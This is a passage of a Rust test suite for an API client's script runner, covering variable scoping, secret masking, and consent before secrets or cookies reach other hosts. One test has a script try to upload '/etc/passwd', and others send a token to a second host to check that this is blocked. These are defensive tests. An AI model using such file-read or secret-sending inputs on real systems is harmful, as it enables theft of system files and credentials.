use std::slice;
use std::sync::atomic::{AtomicBool, Ordering};
use std::sync::{Arc, Mutex};
use std::time::Duration;

use pirap_application::ports::{
    Answer, Clock, CookieJar, DocumentStore, Hop, KeptIn, LineKind, LocalChanges, Proxy,
    ScriptError, ScriptEvent, ScriptFault, ScriptHost, ScriptLine, ScriptMoment, ScriptOrder,
    ScriptOutcome, ScriptValue, SendError, SendOrder, StopSwitch, TestResult, TestVerdict,
    ValueChange, WatchEvent,
};
use pirap_application::save_guard::Answers;
use pirap_application::session::{NewName, Place, SaveOutcome, WorkspaceSession};
use pirap_application::testing::{
    CountingBytes, FakeCallbacks, FakeConsent, FakeScripts, FakeSender, RecordingBrowser,
    RecordingWatcher, answer_to, outcome_of, packages_in_memory,
};
use pirap_application::{SendPorts, SendProblem, SentAnswer, VariableEdit, WhyStopped};
use pirap_domain::history::{NotSentBecause, SendResult, TestCount};
use pirap_domain::request::{Body, Request};
use pirap_domain::{
    Actor, Address, Carried, ClientName, Cookies, DocPath, Document, Event, Group, Level, Scripts,
    SecretSlot, SecretValue, Timestamp, Variable,
};
use serde_json::json;

use crate::lab::{Lab, dev, environment, name, pairs, set, shown, staging};
use crate::sending::{collection, create, path, request};

const LOGIN_TOKEN: &str = "ghx_9fK2mQ7vR4tY8uI3oP6a";

fn folder() -> DocPath {
    path("collections/orders/new/folder.yaml")
}

fn scripts(before: &str, after: &str) -> Scripts {
    Scripts {
        before_request: before.to_owned(),
        after_response: after.to_owned(),
        ..Scripts::default()
    }
}

fn group(title: &str, before: &str, after: &str) -> Group {
    Group {
        name: title.to_owned(),
        scripts: scripts(before, after),
        ..Group::default()
    }
}

fn shop(url: &str) -> Vec<(DocPath, Document)> {
    let request = json!({
        "name": "Create order", "url": url,
        "scripts": {"before_request": "own before", "after_response": "own after"},
    });
    vec![
        (dev(), environment(&[("host", "api.test")])),
        (
            collection(),
            Document::Collection(group("Orders", "collection before", "collection after")),
        ),
        (
            folder(),
            Document::Folder(group("New", "folder before", "folder after")),
        ),
        (create(), self::request(&request.to_string())),
    ]
}

struct Bench {
    lab: Lab,
    session: Arc<WorkspaceSession>,
    sender: Arc<FakeSender>,
    scripts: Arc<FakeScripts>,
    watcher: Arc<RecordingWatcher>,
    consent: FakeConsent,
    stop: StopSwitch,
}

type Values = Vec<(String, String)>;

type Work = dyn Fn(&ScriptOrder, &dyn ScriptHost, &mut ScriptOutcome) + Send + Sync;

impl Bench {
    fn new(documents: Vec<(DocPath, Document)>, work: Box<Work>) -> Self {
        Self::in_a(Lab::new(documents), work)
    }

    fn in_a(lab: Lab, work: Box<Work>) -> Self {
        let session = lab.open();
        session
            .switch_environment(Some(&dev()), &Actor::User)
            .unwrap();
        Self {
            session,
            lab,
            sender: Arc::default(),
            scripts: Arc::new(FakeScripts::new(move |order, host, _| {
                let mut outcome = outcome_of(order);
                work(order, host, &mut outcome);
                outcome
            })),
            watcher: Arc::default(),
            consent: FakeConsent::yes(),
            stop: StopSwitch::default(),
        }
    }

    fn send(&self) -> Result<SentAnswer, SendProblem> {
        self.send_one(&create(), &Actor::User, &self.consent)
    }

    fn ports(&self) -> SendPorts {
        SendPorts {
            sender: self.sender.clone(),
            browser: Arc::new(RecordingBrowser::default()),
            callbacks: Arc::new(FakeCallbacks::new(|_| Ok(Vec::new()))),
            random: Arc::new(CountingBytes::default()),
            scripts: self.scripts.clone(),
            watcher: self.watcher.clone(),
            packages: packages_in_memory(),
        }
    }

    fn send_one(
        &self,
        request: &DocPath,
        actor: &Actor,
        consent: &FakeConsent,
    ) -> Result<SentAnswer, SendProblem> {
        self.session
            .send(&self.ports(), request, actor, consent, &self.stop)
    }

    fn urls(&self) -> Vec<String> {
        let orders = self.sender.orders();
        orders.into_iter().map(|order| order.url).collect()
    }

    fn ran(&self) -> Vec<String> {
        let ran = self.scripts.ran();
        ran.into_iter().map(|order| order.source).collect()
    }

    fn sent(&self) -> (SendResult<String>, Option<TestCount>) {
        let events = self.lab.events().into_iter().rev();
        let mut sent = events.filter_map(|(_, event)| match event {
            Event::RequestSent { result, tests, .. } => Some((result, tests)),
            _ => None,
        });
        let (result, tests) = sent.next().unwrap();
        let text = serde_json::to_string(&result).unwrap();
        (serde_json::from_str(&text).unwrap(), tests)
    }

    fn private(&self, document: &DocPath) -> (Values, Values) {
        let documents = &self.lab.workspace.documents;
        let loaded = documents.load(document).unwrap();
        let locals = loaded.locals.iter();
        let secrets = loaded.secrets.iter();
        (
            locals
                .map(|(name, value)| (name.to_string(), value.text().to_owned()))
                .collect(),
            secrets
                .map(|(slot, value)| (slot.to_string(), value.expose().to_owned()))
                .collect(),
        )
    }
}

fn nothing() -> Box<Work> {
    Box::new(|_, _, _| {})
}

fn on(
    source: &'static str,
    work: impl Fn(&dyn ScriptHost, &mut ScriptOutcome) + Send + Sync + 'static,
) -> Box<Work> {
    Box::new(move |order, host, outcome| {
        if order.source == source {
            work(host, outcome);
        }
    })
}

fn change(level: Level, name: &str, value: Option<&str>) -> ValueChange {
    ValueChange {
        level,
        name: name.to_owned(),
        value: value.map(ScriptValue::from),
    }
}

fn thrown(text: &str, line: u32) -> ScriptError {
    ScriptError {
        fault: ScriptFault::Thrown(text.to_owned()),
        line: Some(line),
        column: None,
    }
}

fn line(text: impl Into<String>) -> ScriptLine {
    ScriptLine {
        kind: LineKind::Log,
        text: text.into(),
        line: Some(1),
    }
}

fn test(title: &str, passes: bool) -> TestResult {
    let verdict = if passes {
        TestVerdict::Passed
    } else {
        TestVerdict::Failed {
            reason: format!("expected {LOGIN_TOKEN}"),
            line: Some(2),
        }
    };
    TestResult {
        name: title.to_owned(),
        verdict,
    }
}

fn get(url: &str) -> Request {
    serde_json::from_value(json!({ "url": url })).unwrap()
}

#[test]
fn scripts_run_from_the_collection_inward_before_the_request_and_again_after_the_answer() {
    let bench = Bench::new(shop("{{host}}/orders"), nothing());
    bench.send().unwrap();
    let expected = [
        "collection before",
        "folder before",
        "own before",
        "collection after",
        "folder after",
        "own after",
    ];
    assert_eq!(bench.ran(), expected);
    let ran = bench.scripts.ran();
    let moments: Vec<_> = ran.iter().map(|order| order.moment).collect();
    assert_eq!(moments[..3], [ScriptMoment::BeforeRequest; 3]);
    assert_eq!(moments[3..], [ScriptMoment::AfterAnswer; 3]);
    assert!(ran[2].answer.is_none() && ran[3].answer.is_some());
    assert_eq!(ran[0].request.url, "{{host}}/orders");
    assert_eq!(
        ran[3].request.url, "http://api.test/orders",
        "as it was sent"
    );
    assert_eq!(ran[1].name, "New");
    let info = &ran[0].info;
    assert_eq!(info.location, ["Orders", "New", "Create order"]);
    assert_eq!(info.request_name, "Create order");
    let levels: Vec<_> = ran[0]
        .levels_nearest_first
        .iter()
        .map(|one| one.level)
        .collect();
    let expected = [
        Level::Run,
        Level::Environment,
        Level::Folder { depth: 0 },
        Level::Collection,
    ];
    assert_eq!(levels, expected);
}

#[test]
fn a_request_can_switch_its_scripts_off() {
    let mut documents = shop("{{host}}");
    documents[3].1 = request(
        r#"{"url":"{{host}}","scripts":{"before_request":"own"},"settings":{"run_scripts":false}}"#,
    );
    let bench = Bench::new(documents, nothing());
    bench.send().unwrap();
    assert_eq!(bench.ran(), [] as [&str; 0]);
    assert_eq!(bench.urls(), ["http://api.test"]);
}

#[test]
fn a_value_of_a_script_is_used_by_the_same_send_and_its_type_reaches_the_next_script() {
    let work = on("collection before", |_, outcome| {
        let number = ValueChange {
            level: Level::Collection,
            name: "order_id".to_owned(),
            value: Some(ScriptValue::Json("5".to_owned())),
        };
        outcome.changes = vec![
            number,
            ValueChange {
                value: Some(ScriptValue::Json("true".to_owned())),
                ..change(Level::Run, "only_now", None)
            },
            change(Level::Environment, "host", Some("other.test")),
        ];
    });
    let bench = Bench::new(shop("{{host}}/{{order_id}}/{{only_now}}"), work);
    bench.send().unwrap();
    assert_eq!(bench.urls(), ["http://other.test/5/true"]);
    let ran = bench.scripts.ran();
    let next = &ran[1].levels_nearest_first;
    let value = |level: usize, name: &str| next[level].values.get(name).cloned();
    assert_eq!(
        value(3, "order_id"),
        Some(ScriptValue::Json("5".to_owned()))
    );
    assert_eq!(
        value(0, "only_now"),
        Some(ScriptValue::Json("true".to_owned()))
    );
    let locals = |document: &DocPath| bench.private(document).0;
    assert_eq!(locals(&collection()), pairs(&[("order_id", "5")]));
    assert_eq!(locals(&dev()), pairs(&[("host", "other.test")]));
    let (saved, _) = bench.lab.on_disk(&dev()).unwrap();
    assert_eq!(
        saved,
        environment(&[("host", "api.test")]),
        "the YAML stays"
    );
}

#[test]
fn a_value_keeps_its_type_until_the_next_request_and_what_the_user_types_is_text() {
    let json = |text: &str| ScriptValue::Json(text.to_owned());
    let user = r#"{"id":7,"token":"blue-horse-7"}"#;
    let values = [
        (Level::Environment, "count", json("5")),
        (Level::Environment, "host", json("5")),
        (Level::Collection, "user", json(user)),
        (Level::Global, "list", json("[1]")),
        (Level::Global, "text", ScriptValue::from("5")),
    ];
    let to_set = values.clone();
    let work = on("own before", move |_, outcome| {
        let changes = to_set.iter().map(|(level, name, value)| ValueChange {
            value: Some(value.clone()),
            ..change(*level, name, None)
        });
        outcome.changes = changes.collect();
    });
    let Bench { lab, session, .. } = {
        let bench = Bench::new(shop("api.test/{{count}}"), work);
        let sent = bench.send().unwrap();
        assert_eq!(bench.urls(), ["http://api.test/5"]);
        assert_eq!(
            sent.scripts.written[2].kept_in,
            KeptIn::SecretFile(collection())
        );
        bench
    };
    session.edit_variable(&dev(), set("host", "5")).unwrap();
    let saved = session.save(&dev(), &Answers::default(), &Actor::User);
    assert!(matches!(saved, Ok(SaveOutcome::Saved { .. })), "{saved:?}");
    drop(session);

    let work = on("own before", |host, _| {
        host.print(line("the token is blue-horse-7"));
    });
    let bench = Bench::in_a(lab, work);
    let sent = bench.send().unwrap();
    assert_eq!(
        sent.scripts.console[0].text.as_str(),
        "the token is ***",
        "a part of a secret is a secret"
    );
    let levels = &bench.scripts.ran()[0].levels_nearest_first;
    for (level, name, value) in values {
        let found = levels.iter().find(|one| one.level == level).unwrap();
        let expected = if name == "host" {
            ScriptValue::from("5")
        } else {
            value
        };
        assert_eq!(found.values.get(name), Some(&expected), "{name}");
    }
}

#[test]
fn a_part_of_a_secret_that_a_script_set_is_hidden_in_the_same_send() {
    let work = |order: &ScriptOrder, host: &dyn ScriptHost, outcome: &mut ScriptOutcome| match order
        .source
        .as_str()
    {
        "own before" => {
            let user = r#"{"id":7,"token":"blue-horse-7"}"#.to_owned();
            outcome.changes = vec![ValueChange {
                value: Some(ScriptValue::Json(user)),
                ..change(Level::Run, "user", None)
            }];
        }
        "own after" => host.print(line("the token is blue-horse-7")),
        _ => {}
    };
    let bench = Bench::new(shop("{{host}}"), Box::new(work));
    let sent = bench.send().unwrap();
    assert_eq!(sent.scripts.console[0].text.as_str(), "the token is ***");
}

#[test]
fn a_value_that_looks_secret_goes_to_the_secret_file_at_every_level() {
    let work = on("own after", |_, outcome| {
        let levels = [Level::Environment, Level::Collection, Level::Global];
        let secret = levels.map(|level| change(level, "session", Some(LOGIN_TOKEN)));
        let plain = levels.map(|level| change(level, "order_id", Some("1042")));
        outcome.changes = secret.into_iter().chain(plain).collect();
        let by_its_name = change(Level::Environment, "password", Some("blue"));
        outcome.changes.push(by_its_name);
    });
    let bench = Bench::new(shop("{{host}}"), work);
    let sent = bench.send().unwrap();
    for document in [collection(), DocPath::globals()] {
        let expected = (
            pairs(&[("order_id", "1042")]),
            pairs(&[("script/session", LOGIN_TOKEN)]),
        );
        assert_eq!(bench.private(&document), expected, "{document}");
    }
    let secrets = [("script/password", "blue"), ("script/session", LOGIN_TOKEN)];
    assert_eq!(bench.private(&dev()).1, pairs(&secrets));
    let written = &sent.scripts.written;
    assert_eq!(written[0].kept_in, KeptIn::SecretFile(dev()));
    assert_eq!(written[5].kept_in, KeptIn::LocalFile(DocPath::globals()));
    assert_eq!(written[0].place.title, "Create order");
    assert!(!format!("{sent:?}").contains(LOGIN_TOKEN));
    assert!(!bench.lab.history_text().contains(LOGIN_TOKEN));
    let global = bench.lab.on_disk(&DocPath::globals()).unwrap().0;
    assert!(global.variables().is_empty(), "no value reaches the YAML");
}

#[test]
fn a_labelled_variable_stays_a_secret_and_a_new_plain_value_takes_the_place_of_a_secret_one() {
    let mut documents = shop("{{host}}");
    documents[1].1 = Document::Collection(Group {
        variables: vec![Variable::secret(name("pin"))],
        ..group("Orders", "", "")
    });
    let work = on("own before", |_, outcome| {
        outcome.changes = vec![
            change(Level::Collection, "pin", Some("12")),
            ValueChange {
                value: Some(ScriptValue::Json(format!("[\"{LOGIN_TOKEN}\"]"))),
                ..change(Level::Environment, "session", None)
            },
            change(Level::Environment, "gone", Some("1")),
        ];
    });
    let bench = Bench::new(documents, work);
    bench.send().unwrap();
    assert_eq!(
        bench.private(&collection()).1,
        pairs(&[("script/pin", "12")])
    );
    let Bench { lab, .. } = bench;
    let work = on("own before", |_, outcome| {
        outcome.changes = vec![
            change(Level::Environment, "session", Some("none")),
            change(Level::Environment, "gone", None),
        ];
    });
    let bench = Bench::in_a(lab, work);
    let sent = bench.send().unwrap();
    assert_eq!(
        bench.private(&dev()),
        (pairs(&[("session", "none")]), vec![])
    );
    assert_eq!(sent.scripts.written[1].kept_in, KeptIn::Removed);
}

#[test]
fn a_value_for_this_send_alone_is_used_hidden_and_never_written() {
    let work = on("own before", |_, outcome| {
        outcome.changes = vec![
            change(Level::Run, "session", Some(LOGIN_TOKEN)),
            change(Level::Environment, "host", None),
        ];
    });
    let bench = Bench::new(shop("api.test/?s={{session}}"), work);
    bench.send().unwrap();
    assert_eq!(bench.urls(), [format!("http://api.test/?s={LOGIN_TOKEN}")]);
    assert_eq!(bench.private(&dev()), (vec![], vec![]));
    assert_eq!(asked(&bench).len(), 1, "a secret goes to a new host");
    assert!(!bench.lab.history_text().contains(LOGIN_TOKEN));

    let work = on("own before", |_, outcome| {
        outcome.changes = vec![change(Level::Environment, "host", None)];
    });
    let bench = Bench::new(shop("{{host}}"), work);
    let missing = bench.send();
    assert!(
        matches!(missing, Err(SendProblem::Missing(_))),
        "{missing:?}"
    );
}

#[test]
fn a_value_that_has_no_place_is_told_and_harms_nothing() {
    let work = on("own before", |_, outcome| {
        outcome.changes = vec![
            change(Level::Environment, "a", Some("1")),
            change(Level::Run, "not a {{name}}", Some("1")),
        ];
    });
    let bench = Bench::new(shop("api.test"), work);
    bench
        .session
        .switch_environment(None, &Actor::User)
        .unwrap();
    let sent = bench.send().unwrap();
    let kept: Vec<_> = sent
        .scripts
        .written
        .iter()
        .map(|one| &one.kept_in)
        .collect();
    assert_eq!(kept, [&KeptIn::Nowhere; 2]);
}

#[test]
fn a_script_that_fails_before_the_request_stops_it_and_names_the_script_and_the_line() {
    let work = on("folder before", |host, outcome| {
        host.print(line("started"));
        outcome.error = Some(thrown(&format!("TypeError: {LOGIN_TOKEN}"), 3));
    });
    let bench = Bench::new(shop("{{host}}"), work);
    let Err(SendProblem::ScriptStopped(stopped)) = bench.send() else {
        panic!("the script did not stop it");
    };
    assert_eq!(bench.ran(), ["collection before", "folder before"]);
    assert_eq!(bench.urls(), [] as [&str; 0]);
    assert_eq!(stopped.place.document, folder());
    assert_eq!(
        stopped.to_string(),
        "the Pre-request script of New stopped at line 3: TypeError: ***"
    );
    assert_eq!(stopped.report.console[0].text.as_str(), "started");
    let because = NotSentBecause::ScriptFailed {
        script: "New".to_owned(),
        line: Some(3),
        error: "TypeError: ***".to_owned(),
    };
    assert_eq!(bench.sent(), (SendResult::NotSent { because }, None));
}

#[test]
fn a_script_can_skip_the_request() {
    let work = on("own before", |_, outcome| outcome.skips_request = true);
    let bench = Bench::new(shop("{{host}}"), work);
    let Err(SendProblem::ScriptStopped(stopped)) = bench.send() else {
        panic!("the script did not skip it");
    };
    assert_eq!(stopped.why, WhyStopped::SkippedTheRequest);
    assert_eq!((bench.urls().len(), bench.ran().len()), (0, 3));
    let because = NotSentBecause::ScriptSkippedIt {
        script: "Create order".to_owned(),
    };
    assert_eq!(bench.sent().0, SendResult::NotSent { because });
}

#[test]
fn every_script_after_the_answer_runs_and_history_counts_the_tests() {
    let work: Box<Work> = Box::new(|order, host, outcome| match order.source.as_str() {
        "collection after" => {
            outcome.tests = vec![test("is created", true)];
            outcome.error = Some(thrown("ReferenceError: x", 7));
        }
        "own after" => {
            host.print(line("a line of the console"));
            outcome.tests = vec![test("is fast", false)];
        }
        _ => {}
    });
    let bench = Bench::new(shop("{{host}}"), work);
    let sent = bench.send().unwrap();
    let problem = &sent.scripts.problems[0];
    assert_eq!(
        (problem.place.title.as_str(), problem.error.line),
        ("Orders", Some(7))
    );
    let TestVerdict::Failed { reason, .. } = &sent.scripts.tests[1].result.verdict else {
        panic!("{:?}", sent.scripts.tests);
    };
    assert_eq!(reason, "expected ***");
    let count = TestCount { passed: 1, all: 2 };
    assert_eq!(bench.sent().1, Some(count));
    let history = bench.lab.history_text();
    assert!(!history.contains("a line of the console") && !history.contains("is fast"));
}

#[test]
fn nothing_runs_after_a_stop() {
    let bench = Bench::new(shop("{{host}}"), nothing());
    let stop = bench.stop.clone();
    let bench = Bench {
        sender: Arc::new(FakeSender::new(move |order, _| {
            stop.stop();
            Ok(answer_to(order, 200, &[], ""))
        })),
        ..bench
    };
    bench.send().unwrap();
    assert_eq!(bench.ran().len(), 3, "only the scripts before the request");

    let work = on("own before", |_, outcome| {
        outcome.error = Some(ScriptError {
            fault: ScriptFault::Stopped,
            line: None,
            column: None,
        });
    });
    let bench = Bench::new(shop("{{host}}"), work);
    assert!(matches!(bench.send(), Err(SendProblem::NotAnswered { .. })));
    assert_eq!(bench.sent().0, SendResult::Stopped);
    assert_eq!(bench.urls().len(), 0);
}

#[test]
fn a_line_is_hidden_before_it_is_cut_and_only_the_first_lines_are_kept() {
    let work = on("own after", |host, _| {
        let start = "a ".repeat(5 * 1024 - 5);
        host.print(line(format!("{start}{LOGIN_TOKEN} end")));
        host.print(line("b ".repeat(10 * 1024)));
        for _ in 0..1199 {
            host.print(line("again"));
        }
    });
    let bench = Bench::new(shop("{{host}}"), work);
    let sent = bench.send().unwrap();
    let first = sent.scripts.console[0].text.as_str();
    assert!(first.len() <= 10 * 1024 && !first.contains("ghx_"));
    assert_eq!(sent.scripts.console[1].text.as_str().len(), 10 * 1024);
    assert_eq!(sent.scripts.console.len(), 1000);
    assert_eq!(sent.scripts.lines_left_out, 201);
}

#[test]
fn lines_are_seen_while_the_script_still_runs() {
    let seen = Arc::new(Mutex::new(0));
    let watcher = Arc::new(RecordingWatcher::default());
    let work = {
        let (seen, watcher) = (seen.clone(), watcher.clone());
        on("own before", move |host, _| {
            host.print(line("one"));
            *seen.lock().unwrap() = watcher.events().len();
        })
    };
    let bench = Bench {
        watcher: watcher.clone(),
        ..Bench::new(shop("{{host}}"), work)
    };
    bench.send().unwrap();
    assert_eq!(*seen.lock().unwrap(), 1);
    let ScriptEvent::Printed(printed) = &watcher.events()[0] else {
        panic!("{:?}", watcher.events());
    };
    assert_eq!(
        (printed.line, printed.place.document.clone()),
        (Some(1), create())
    );
}

#[test]
fn a_secret_that_was_only_known_at_the_end_is_hidden_in_the_report() {
    let work = on("own after", |host, outcome| {
        host.print(line("the pin is blue-horse"));
        outcome.changes = vec![change(Level::Environment, "password", Some("blue-horse"))];
    });
    let bench = Bench::new(shop("{{host}}"), work);
    let sent = bench.send().unwrap();
    assert_eq!(sent.scripts.console[0].text.as_str(), "the pin is ***");
}

fn answer_or_error(result: Result<Answer, String>, into: &Mutex<Vec<String>>) {
    let text = result.map_or_else(|error| error, |answer| answer.status.to_string());
    into.lock().unwrap().push(text);
}

#[test]
fn a_request_of_a_script_has_the_variables_the_cookies_and_no_file_the_user_did_not_choose() {
    let said = Arc::new(Mutex::new(Vec::new()));
    let work = {
        let said = said.clone();
        on("own before", move |host, _| {
            let stop = StopSwitch::default();
            answer_or_error(host.send(&get("http://{{host}}/login"), &[], &stop), &said);
            let file: Request = serde_json::from_value(json!({
                "url": "http://api.test/", "body": {"kind": "binary", "file": "/etc/passwd"},
            }))
            .unwrap();
            answer_or_error(host.send(&file, &[], &stop), &said);
            answer_or_error(host.send(&get("{{missing}}"), &[], &stop), &said);
        })
    };
    let bench = Bench::new(shop("{{host}}/orders"), work);
    bench.send().unwrap();
    assert_eq!(
        bench.urls(),
        ["http://api.test/login", "http://api.test/orders"]
    );
    let said = said.lock().unwrap();
    assert_eq!(said[0], "200");
    assert!(said[1].contains("/etc/passwd"), "{}", said[1]);
    assert!(said[2].contains("missing"), "{}", said[2]);
    assert!(bench.sender.orders()[0].cookies.is_some());
    assert_eq!(bench.consent.asked().len(), 0, "no secret was in reach");
}

#[test]
fn a_request_of_a_script_uses_what_the_script_set_or_removed_before_it() {
    let said = Arc::new(Mutex::new(Vec::new()));
    let work = {
        let said = said.clone();
        on("own before", move |host, outcome| {
            let stop = StopSwitch::default();
            let login = get("http://{{host}}/{{user}}/{{area}}/{{team}}");
            let mut set = vec![
                change(Level::Environment, "host", Some("other.test")),
                change(Level::Collection, "area", Some("north")),
                change(Level::Global, "team", Some("red")),
                change(Level::Run, "user", Some("ann")),
            ];
            answer_or_error(host.send(&login, &set, &stop), &said);
            set.push(change(Level::Environment, "area", Some("south")));
            answer_or_error(host.send(&login, &set, &stop), &said);
            set[3].value = None;
            answer_or_error(host.send(&login, &set, &stop), &said);
            outcome.changes = set;
        })
    };
    let bench = Bench::new(shop("{{host}}/{{area}}"), work);
    bench.send().unwrap();
    let expected = [
        "http://other.test/ann/north/red",
        "http://other.test/ann/south/red",
        "http://other.test/south",
    ];
    assert_eq!(bench.urls(), expected);
    let said = said.lock().unwrap();
    assert!(said[2].contains("user"), "{}", said[2]);
}

#[test]
fn a_token_a_script_just_made_asks_before_its_own_request_and_stays_hidden() {
    for level in [Level::Run, Level::Environment, Level::Collection] {
        let said = Arc::new(Mutex::new(Vec::new()));
        let work = {
            let said = said.clone();
            on("own before", move |host, outcome| {
                let stop = StopSwitch::default();
                let set = [change(level, "login_token", Some(LOGIN_TOKEN))];
                let request = get("http://other.test/{{login_token}}");
                answer_or_error(host.send(&request, &set, &stop), &said);
                let shown = host.secrets().hide(LOGIN_TOKEN.to_owned());
                said.lock().unwrap().push(shown);
                host.print(line(LOGIN_TOKEN));
                outcome.changes = vec![change(level, "login_token", Some("later"))];
            })
        };
        let refused = Bench {
            consent: FakeConsent::no(),
            ..Bench::new(shop("{{host}}"), work)
        };
        let _ = refused.send();
        let script = Carried::Script {
            document: collection(),
        };
        assert!(
            asked(&refused).contains(&("other.test".to_owned(), script)),
            "{level:?}"
        );
        assert!(!refused.urls().iter().any(|url| url.contains("other.test")));
        let said = said.lock().unwrap();
        assert!(said[0].contains("other.test"), "{}", said[0]);
        assert_eq!(said[1], "***", "{level:?}");
        assert!(!refused.lab.history_text().contains(LOGIN_TOKEN));
    }
}

#[test]
fn a_plain_value_a_script_set_over_a_secret_still_asks_about_what_was_in_reach() {
    let lab = Lab::new({
        let mut documents = shop("{{host}}");
        let pin = Variable::secret(name("pin"));
        documents[0].1.variables_mut().unwrap().push(pin);
        documents
    });
    lab.put_secret(&dev(), "pin", "blue-horse");
    let work = on("own before", |host, _| {
        let set = [change(Level::Environment, "pin", Some("red cow"))];
        let request = get("http://other.test/?pin={{pin}}");
        host.send(&request, &set, &StopSwitch::default()).unwrap();
    });
    let bench = Bench::in_a(lab, work);
    bench.send().unwrap();
    assert!(bench.urls()[0].contains("red"), "{:?}", bench.urls());
    let first = bench.sender.orders().remove(0);
    assert!(first.is_payload_private);
    let hosts = asked(&bench).into_iter().map(|(host, _)| host);
    assert!(hosts.into_iter().any(|host| host == "other.test"));
    assert!(!bench.lab.history_text().contains("red cow"));
}

#[test]
fn a_request_of_a_script_takes_the_proxy_the_check_of_the_server_and_the_time_of_its_request() {
    let mut documents = shop("{{host}}");
    documents[3].1 = request(
        r#"{"url":"{{host}}","scripts":{"before_request":"own before"},
            "settings":{"proxy":"off","verify_tls":false,"timeout_ms":1500,"send_auth_to_other_hosts":true}}"#,
    );
    let work = on("own before", |host, _| {
        let _ = host.send(&get("http://api.test/"), &[], &StopSwitch::default());
    });
    let bench = Bench::new(documents, work);
    bench.send().unwrap();
    let settings = bench.sender.orders().remove(0).settings;
    assert_eq!(settings.proxy, Proxy::Off);
    assert_eq!(settings.timeout, Some(Duration::from_millis(1500)));
    assert!(!settings.verify_tls && !settings.send_auth_to_other_hosts);
}

#[test]
fn the_answers_a_script_asks_for_have_a_limit_together() {
    let said = Arc::new(Mutex::new(Vec::new()));
    let work = {
        let said = said.clone();
        on("own before", move |host, _| {
            for _ in 0..2 {
                let answer = host.send(&get("http://api.test/"), &[], &StopSwitch::default());
                answer_or_error(answer, &said);
            }
        })
    };
    let bench = Bench {
        sender: Arc::new(FakeSender::new(|order, _| {
            Ok(answer_to(order, 200, &[], vec![0; 40 * 1024 * 1024]))
        })),
        ..Bench::new(shop("{{host}}"), work)
    };
    bench.send().unwrap();
    let said = said.lock().unwrap();
    assert_eq!(said[0], "200");
    assert!(said[1].contains("larger than"), "{}", said[1]);
}

fn asked(bench: &Bench) -> Vec<(String, Carried)> {
    let asked = bench.consent.asked().into_iter().flatten();
    asked.map(|one| (one.to.host, one.what)).collect()
}

#[test]
fn a_script_with_a_secret_in_reach_asks_once_for_each_host_and_collection() {
    let mut documents = shop("{{host}}/orders");
    documents[1].1 = Document::Collection(Group {
        variables: vec![Variable::secret(name("pin"))],
        ..group("Orders", "collection before", "")
    });
    let lab = Lab::new(documents);
    lab.put_secret(&collection(), "pin", "blue-horse");
    let work = on("own before", |host, _| {
        let stop = StopSwitch::default();
        let _ = host.send(&get("http://other.test/"), &[], &stop);
    });
    let bench = Bench::in_a(lab, work);
    bench.send().unwrap();
    let script = Carried::Script {
        document: collection(),
    };
    let expected = [
        ("other.test".to_owned(), script.clone()),
        ("api.test".to_owned(), script),
    ];
    assert_eq!(asked(&bench), expected);
    bench.send().unwrap();
    assert_eq!(asked(&bench).len(), 2, "both are known now");
    let order = bench.sender.orders().pop().unwrap();
    assert!(order.is_payload_private);
}

#[test]
fn a_labelled_secret_that_a_script_removed_stays_a_secret_until_the_send_ends() {
    for (level, holder) in [
        (Level::Environment, dev()),
        (Level::Collection, collection()),
    ] {
        let badge = Variable::secret(name("badge"));
        let mut documents = shop("{{host}}/orders");
        for (_, document) in &mut documents[..2] {
            document.variables_mut().unwrap().push(badge.clone());
        }
        let lab = Lab::new(documents);
        lab.put_secret(&holder, "badge", "blue-horse");
        let work = move |order: &ScriptOrder, _: &dyn ScriptHost, outcome: &mut ScriptOutcome| {
            let value = match order.source.as_str() {
                "collection before" => None,
                "folder before" => Some("red cow"),
                _ => return,
            };
            outcome.changes.push(change(level, "badge", value));
        };
        let bench = Bench::in_a(lab, Box::new(work));
        bench.send().unwrap();
        let (locals, secrets) = bench.private(&holder);
        assert_eq!(locals, [], "{level:?}");
        assert!(
            secrets.iter().any(|(_, value)| value == "red cow"),
            "{level:?}"
        );
        assert!(!bench.lab.history_text().contains("red cow"));
    }
}

#[test]
fn a_request_of_a_script_that_nobody_agreed_to_is_not_sent() {
    let lab = Lab::new(shop("{{host}}"));
    lab.put_secret(&dev(), "pin", "blue-horse");
    lab.edit_outside(&dev(), {
        let mut document = environment(&[("host", "api.test")]);
        document
            .variables_mut()
            .unwrap()
            .push(Variable::secret(name("pin")));
        document
    });
    let said = Arc::new(Mutex::new(Vec::new()));
    let work = {
        let said = said.clone();
        on("own before", move |host, _| {
            let stop = StopSwitch::default();
            answer_or_error(host.send(&get("http://other.test/"), &[], &stop), &said);
        })
    };
    let bench = Bench {
        consent: FakeConsent::no(),
        ..Bench::in_a(lab, work)
    };
    let problem = bench.send();
    assert!(
        matches!(problem, Err(SendProblem::NotAgreed(_))),
        "{problem:?}"
    );
    assert_eq!(bench.urls().len(), 0);
    let said = said.lock().unwrap();
    assert!(said[0].contains("other.test"), "{}", said[0]);
    let because = NotSentBecause::NobodyAgreed {
        hosts: vec!["api.test:80".to_owned()],
    };
    assert_eq!(bench.sent().0, SendResult::NotSent { because });
}

fn put_a_cookie(bench: &Bench, url: &str) {
    let from = Address::of(url).unwrap();
    let change = |cookies: &mut Cookies| {
        let now = Timestamp::from_millis(0);
        cookies.take("cart=7", &from, now).unwrap();
    };
    bench.session.change_cookies(change).unwrap();
}

#[test]
fn cookies_that_a_script_read_ask_before_they_go_to_another_scheme_host_or_port() {
    let asks = |from: &'static str, to: &str| {
        let reads = on("own before", move |script, _| {
            let jar: Arc<dyn CookieJar> = script.cookies().unwrap();
            assert_eq!(jar.header_for(from).unwrap().expose(), "cart=7");
        });
        let bench = Bench::new(shop(to), reads);
        put_a_cookie(&bench, from);
        bench.send().unwrap();
        let order = &bench.sender.orders()[0];
        assert!(order.is_payload_private, "{from} {to}");
        asked(&bench).len()
    };
    assert_eq!(asks("http://api.test/", "http://api.test/orders"), 0);
    assert_eq!(asks("http://bank.test/", "http://api.test/orders"), 1);
    assert_eq!(asks("https://api.test/", "http://api.test/orders"), 1);
    assert_eq!(asks("https://api.test/", "https://api.test:8443/"), 1);
}

const ROUTE_OF_THE_WORKSPACE: &str = r#"{"proxy":{"custom":{"url":"http://proxy.test:3128"}}}"#;
const UNCHECKED_ROUTE: &str = r#"{"verify_tls":false}"#;

fn shop_by(url: &str, settings: &str) -> Vec<(DocPath, Document)> {
    let mut documents = shop(url);
    let Document::Request(request) = &mut documents[3].1 else {
        panic!("the last one is the request");
    };
    request.settings = serde_json::from_str(settings).unwrap();
    documents
}

#[test]
fn cookies_that_a_script_read_ask_before_they_take_another_route_to_their_own_server() {
    let carried = |settings: &str| {
        let reads = on("own before", |script, _| {
